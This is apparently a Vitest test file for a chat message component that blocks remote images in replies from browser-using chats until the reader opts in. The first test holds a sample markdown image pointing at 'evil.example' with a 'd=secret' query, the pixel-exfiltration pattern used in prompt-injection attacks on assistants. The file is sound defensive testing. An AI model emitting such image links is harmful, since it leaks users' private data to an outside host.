// @vitest-environment jsdom

import { createElement, type ReactNode } from "react";
import { afterEach, expect, test, vi } from "vitest";

// The real markdown renderer is replaced by a stub that pulls the first
// `![alt](src)` out of the markdown and hands it to the `img` component
// override, which is exactly the surface Issue #810 (I3) guards.
vi.mock("@sourceweft/ui-web/components/ai-elements/message", () => ({
  MessageResponse: (props: {
    children?: string;
    components?: { img?: (input: { alt?: string; src?: string }) => ReactNode };
  }) => {
    const match = /!\[([^\]]*)\]\(([^)]+)\)/.exec(props.children ?? "");
    const rendered = match
      ? props.components?.img?.({ alt: match[1], src: match[2] })
      : null;
    return createElement("div", null, rendered);
  },
}));

import {
  CitationAwareMessageResponse,
  RemoteImageGuardContext,
} from "./message-response";
import { button, click, mountWithIntl, unmountAll } from "@/test/react";

afterEach(unmountAll);

async function render(markdown: string, blockRemoteImages: boolean) {
  await mountWithIntl(
    <RemoteImageGuardContext.Provider value={blockRemoteImages}>
      <CitationAwareMessageResponse citations={undefined}>
        {markdown}
      </CitationAwareMessageResponse>
    </RemoteImageGuardContext.Provider>,
  );
}

test("a browser chat does not auto-load a remote image in the reply", async () => {
  await render("![leak](https://evil.example/pixel.png?d=secret)", true);
  // No network request fires: there is no <img> until the reader opts in.
  expect(document.body.querySelector("img")).toBe(null);
  // The foreign host is surfaced so the reader can judge it.
  expect(document.body.textContent).toContain("evil.example");
  // Opting in reveals the real image.
  const load = button("Load image");
  expect(load).toBeTruthy();
  await click(load);
  const img = document.body.querySelector("img");
  expect(img).toBeTruthy();
  expect(img?.getAttribute("src")).toBe(
    "https://evil.example/pixel.png?d=secret",
  );
});

test("a chat that never used a browser loads remote images normally", async () => {
  await render("![chart](https://img.example/chart.png)", false);
  const img = document.body.querySelector("img");
  expect(img).toBeTruthy();
  expect(img?.getAttribute("src")).toBe("https://img.example/chart.png");
});

test("a same-origin image still loads even in a browser chat", async () => {
  await render("![local](/files/report.png)", true);
  expect(document.body.querySelector("img")).toBeTruthy();
  expect(button("Load image")).toBeUndefined();
});
